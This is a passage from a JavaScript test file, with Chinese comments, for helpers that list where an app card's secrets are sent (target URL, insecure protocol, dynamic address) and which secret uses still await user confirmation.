  assert.deepEqual(secretUsages(card, ''), [])
  assert.deepEqual(secretUsages(null, 'token'), [])
  assert.deepEqual(secretUsages({ sources: 'x', rules: [null, { id: 'r', actions: 'x' }], onClick: null, view: { children: [null] } }, 'token'), [], '规格写坏了也不抛错')

  // 目标的取法：先展开参数；端口用默认值时省略；源定不下来的给出字面地址（太长就截断）
  const one = (config, values = {}) => secretUsages(cardOf('c', { params: { schema: [], values }, sources: [{ id: 'main', type: 'http', config }] }), 't')[0]
  assert.equal(one({ url: 'https://api.example.com:443/x?key={{secret.t}}' }).target, 'https://api.example.com')
  assert.equal(one({ url: ' http://{{params.host}}:{{params.port}}/x ', body: '{{secret.t}}' }, { host: 'h.example.com', port: 8080 }).target, 'http://h.example.com:8080')
  assert.equal(one({ url: '{{params.base}}/x', headers: { A: '{{secret.t}}' } }, { base: 'https://api.example.com/v2' }).target, 'https://api.example.com')
  // 参数值里带着密钥引用：和宿主一样按展开之后的内容算
  assert.equal(one({ url: 'https://api.example.com/x', headers: { A: '{{params.auth}}' } }, { auth: 'Bearer {{secret.t}}' }).target, 'https://api.example.com')
  const dynamic = one({ url: `https://{{main.host}}/${'x'.repeat(200)}`, headers: { A: '{{secret.t}}' } })
  assert.deepEqual([dynamic.kind, dynamic.target, dynamic.unpinned, dynamic.insecure], ['dynamic', null, true, false])
  assert.equal(dynamic.text.length, '发送到 （地址运行时才确定）'.length + 81, '太长的字面地址截断显示')
  assert.equal(one({ url: 'ftp://{{main.host}}/x?k={{secret.t}}' }).insecure, true, '明写着不是 https 的协议：标出未加密')
  assert.equal(one({ url: '{{main.url}}', body: '{{secret.t}}' }).insecure, false, '看不出协议的不乱说')

  // 还等着确认的使用位置：只认这个键的密钥使用
  const runtime = { pendingAuth: [
    { kind: 'secret', where: 'sources.main', key: 'token', target: 'https://api.example.com:8443', value: '密钥「token」 → https://api.example.com:8443', fingerprint: 'fp_s1' },
    { kind: 'secret', where: 'sources.cmd', key: 'token', target: 'local-command', value: '密钥「token」 → 本机命令', fingerprint: 'fp_s2' },
    { kind: 'secret', where: 'sources.other', key: 'smtp', target: 'https://other.example.com', value: '密钥「smtp」 → https://other.example.com', fingerprint: 'fp_s3' },
    { kind: 'command', where: 'sources.cmd', value: 'curl …', fingerprint: 'fp_c' }
  ] }
  assert.deepEqual(pendingSecretUses(runtime, 'token').map(item => item.fingerprint), ['fp_s1', 'fp_s2'])
  assert.deepEqual(pendingSecretUses(runtime, 'smtp').map(item => [item.target, item.value]), [['https://other.example.com', '密钥「smtp」 → https://other.example.com']])
  assert.deepEqual(pendingSecretUses(runtime, 'unused'), [])
  assert.deepEqual(pendingSecretUses(undefined, 'token'), [])
})
